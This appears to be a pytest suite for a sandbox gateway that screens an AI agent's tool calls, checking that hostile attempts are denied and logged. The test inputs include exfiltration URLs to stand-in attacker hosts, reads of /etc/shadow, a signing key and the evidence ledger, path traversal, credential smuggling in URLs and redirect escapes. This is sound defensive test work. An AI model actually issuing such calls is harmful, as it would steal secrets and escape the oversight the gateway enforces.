"""Adversarial agent gateway suite (spec §9, AG-1..AG-8).

Runs the hostile task fixture (packages/sandbox-runtime/tests/adversarial/
fixtures/agent_hostile_task.json is the canonical list) through the REAL
ToolGateway with a fake network. Every attempt must be DENIED (or capped)
AND recorded — the security boundary is the gateway, never the model.

The fixture's oversized placeholders are materialized here with real
payloads.
"""

from __future__ import annotations

import hashlib
import json
import threading
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from urllib.parse import urlparse, urlunparse

import pytest

from workflo_worker import agent_tools
from workflo_worker.agent_tools import (
    MAX_LISTED_FILES,
    MAX_LOG_LINES,
    MAX_REQUEST_BODY_BYTES,
    MAX_URL_LENGTH,
    ToolGateway,
)


@pytest.fixture
def gateway(tmp_path):
    records = tmp_path / "agent_tool_calls.jsonl"
    log = tmp_path / "app.log"
    log.write_text("line1\nline2\n")
    return ToolGateway(records, app_log_path=log)


def _records(gateway) -> list[dict]:
    path = Path(gateway.records_path)
    if not path.exists():
        return []
    return [json.loads(l) for l in path.read_text().splitlines() if l.strip()]


class TestHostileNetworkAttempts:
    def test_external_exfiltration_denied(self, gateway):
        r = gateway.call("http_get", {"url": "http://exfiltrate.example.com/steal"})
        assert r["denied"] is True

    def test_suffix_lookalike_denied(self, gateway):
        r = gateway.call("http_get", {"url": "http://evil.workflo.internal.evil.com/"})
        assert r["denied"] is True

    def test_userinfo_smuggling_denied(self, gateway):
        """http://user@app.workflo.internal has a valid suffix but embeds
        credentials — denied (AG-4)."""
        r = gateway.call("http_get", {"url": "http://user@app.workflo.internal/"})
        assert r["denied"] is True

    def test_oversized_url_denied(self, gateway):
        url = "http://app.workflo.internal/" + "x" * (MAX_URL_LENGTH)
        r = gateway.call("http_get", {"url": url})
        assert r["denied"] is True

    def test_oversized_body_denied(self, gateway):
        body = {"blob": "x" * (MAX_REQUEST_BODY_BYTES + 1)}
        r = gateway.call("http_post",
                         {"url": "http://app.workflo.internal:3000/", "body": body})
        assert r["denied"] is True


class TestHostileFileAttempts:
    def test_host_sensitive_file_denied(self, gateway):
        r = gateway.call("read_file", {"path": "/etc/shadow"})
        assert r["denied"] is True

    def test_traversal_denied(self, gateway):
        r = gateway.call("read_file", {"path": "/workflo/artifacts/../../etc/shadow"})
        assert r["denied"] is True

    def test_signing_key_denied(self, gateway):
        r = gateway.call("read_file", {"path": "/workflo/signing_key.pem"})
        assert r["denied"] is True

    def test_ledger_read_denied(self, gateway):
        """The evidence ledger is host-side — no sandbox path may reach it."""
        r = gateway.call("read_file", {"path": "/workflo/evidence/events.jsonl"})
        assert r["denied"] is True

    def test_scheme_smuggling_denied(self, gateway):
        r = gateway.call("read_file", {"path": "file:///etc/passwd"})
        assert r["denied"] is True


class TestUnknownAndShellAttempts:
    def test_unknown_tool_denied_and_recorded(self, gateway):
        r = gateway.call("shell", {"cmd": "id"})
        assert r["denied"] is True
        assert "unknown tool" in r["reason"]


class TestCappedTools:
    """Caps enforce bounded behavior without a denial — the cap is the
    containment (AG-3)."""

    def test_log_lines_capped(self, gateway):
        r = gateway.call("read_log", {"lines": 1000000})
        assert r["denied"] is False
        assert r["ok"] is True
        assert r["result_summary"]["line_count"] <= MAX_LOG_LINES

    def test_list_files_bounded(self, gateway, tmp_path, monkeypatch):
        """list_files never exceeds the file-count cap — even with a
        directory full of files."""
        from workflo_worker import agent_tools

        monkeypatch.setattr(agent_tools, "ALLOWED_FILE_ROOTS", (str(tmp_path),))
        # _path_allowed is imported by value into the module's helpers; the
        # module-level constant is what _list_files consults.
        for i in range(50):
            (tmp_path / f"file_{i}.txt").write_text("x")
        (tmp_path / "deep1" / "deep2").mkdir(parents=True)

        r = gateway.call("list_files", {"path": str(tmp_path)})
        assert r["denied"] is False
        assert r["ok"] is True
        files = r.get("result_summary", {}).get("files", [])
        assert len(files) <= MAX_LISTED_FILES


class TestEveryAttemptRecorded:
    def test_denials_all_recorded(self, gateway):
        attempts = [
            ("http_get", {"url": "http://exfiltrate.example.com/"}),
            ("read_file", {"path": "/etc/shadow"}),
            ("shell", {"cmd": "id"}),
            ("http_post", {"url": "http://app.workflo.internal/",
                           "body": {"blob": "x" * (MAX_REQUEST_BODY_BYTES + 1)}}),
        ]
        for tool, args in attempts:
            gateway.call(tool, args)

        records = _records(gateway)
        assert len(records) == len(attempts)
        assert all(r["denied"] for r in records)
        # Sequence integrity — a hostile agent can't hide an attempt by
        # renumbering; the host's monotonic seq is the cross-check (F-6).
        assert [r["seq"] for r in records] == [1, 2, 3, 4]


@pytest.mark.parametrize("tool", ["read_file", "list_files"])
def test_relative_paths_denied_inside_allowed_root(gateway, tmp_path, monkeypatch, tool):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("workflo_worker.agent_tools.ALLOWED_FILE_ROOTS", (str(tmp_path),))
    assert gateway.call(tool, {"path": "sample.txt"})["denied"] is True


class _Redirector(BaseHTTPRequestHandler):
    location = ""

    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", _Redirector.location)
        self.end_headers()

    def log_message(self, *args):
        pass


class _Canary(BaseHTTPRequestHandler):
    hits: list[str] = []

    def do_GET(self):
        _Canary.hits.append(self.path)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"canary")

    def log_message(self, *args):
        pass


@pytest.fixture
def redirector():
    httpd = HTTPServer(("127.0.0.1", 0), _Redirector)
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    yield httpd
    httpd.shutdown()


@pytest.fixture
def canary():
    _Canary.hits = []
    httpd = HTTPServer(("127.0.0.1", 0), _Canary)
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    yield httpd
    httpd.shutdown()


def _redirecting_gateway(records, redirector):
    """Gateway whose opener rewrites the permitted host to the local
    redirector, while still using the production safe-redirect opener."""
    port = redirector.server_port

    def opener(request, timeout=None):
        parsed = urlparse(request.full_url)
        rewritten = urlunparse(parsed._replace(netloc=f"127.0.0.1:{port}"))
        inner = urllib.request.Request(
            rewritten, data=request.data, method=request.get_method()
        )
        return agent_tools._DEFAULT_OPENER.open(inner, timeout=timeout)

    return ToolGateway(records, opener=opener)


class TestRedirectBoundary:
    """A validated initial URL must not be able to redirect elsewhere."""

    def test_redirect_to_unchecked_host_denied_before_contact(
        self, gateway, redirector, canary
    ):
        _Redirector.location = f"http://127.0.0.1:{canary.server_port}/steal"
        gw = _redirecting_gateway(gateway.records_path, redirector)

        r = gw.call("http_get", {"url": "http://app.workflo.internal:3000/start"})

        assert r["denied"] is True
        assert _Canary.hits == []  # the unchecked destination was never contacted

    def test_redirect_to_external_suffix_lookalike_denied(
        self, gateway, redirector, canary
    ):
        _Redirector.location = (
            f"http://evil.workflo.internal.attacker.com:{canary.server_port}/steal"
        )
        gw = _redirecting_gateway(gateway.records_path, redirector)

        r = gw.call("http_get", {"url": "http://app.workflo.internal:3000/start"})

        assert r["denied"] is True
        assert _Canary.hits == []

    def test_redirect_to_https_denied(self, gateway, redirector):
        _Redirector.location = "https://app.workflo.internal/secure"
        gw = _redirecting_gateway(gateway.records_path, redirector)

        r = gw.call("http_get", {"url": "http://app.workflo.internal:3000/start"})

        assert r["denied"] is True
        assert "scheme" in r["reason"]

    def test_redirect_with_userinfo_denied(self, gateway, redirector):
        _Redirector.location = "http://user:pass@app.workflo.internal/"
        gw = _redirecting_gateway(gateway.records_path, redirector)

        r = gw.call("http_get", {"url": "http://app.workflo.internal:3000/start"})

        assert r["denied"] is True
        assert "credentials" in r["reason"]


class TestBoundedFileReads:
    """read_file hashes incrementally under a hard size cap."""

    def test_oversized_file_rejected(self, gateway, tmp_path, monkeypatch):
        monkeypatch.setattr(agent_tools, "ALLOWED_FILE_ROOTS", (str(tmp_path),))
        monkeypatch.setattr(agent_tools, "MAX_HASH_FILE_BYTES", 4096)
        big = tmp_path / "big.bin"
        big.write_bytes(b"x" * 4097)

        r = gateway.call("read_file", {"path": str(big)})

        assert r["ok"] is False
        assert "exceeds" in r["result_summary"]["error"]

    def test_hash_is_incremental_and_correct(self, gateway, tmp_path, monkeypatch):
        monkeypatch.setattr(agent_tools, "ALLOWED_FILE_ROOTS", (str(tmp_path),))
        monkeypatch.setattr(agent_tools, "HASH_CHUNK_BYTES", 7)
        data = bytes(range(256)) * 100
        sample = tmp_path / "sample.bin"
        sample.write_bytes(data)

        r = gateway.call("read_file", {"path": str(sample)})

        assert r["ok"] is True
        assert r["result_summary"]["content_sha256"] == hashlib.sha256(data).hexdigest()
        assert len(r["result_summary"]["content_preview"]) <= 512

    def test_read_file_never_materializes_whole_file(
        self, gateway, tmp_path, monkeypatch
    ):
        monkeypatch.setattr(agent_tools, "ALLOWED_FILE_ROOTS", (str(tmp_path),))
        sample = tmp_path / "sample.bin"
        sample.write_bytes(b"abc" * 1000)

        def boom(self):
            raise AssertionError("whole-file read")

        monkeypatch.setattr(Path, "read_bytes", boom)
        r = gateway.call("read_file", {"path": str(sample)})

        assert r["ok"] is True
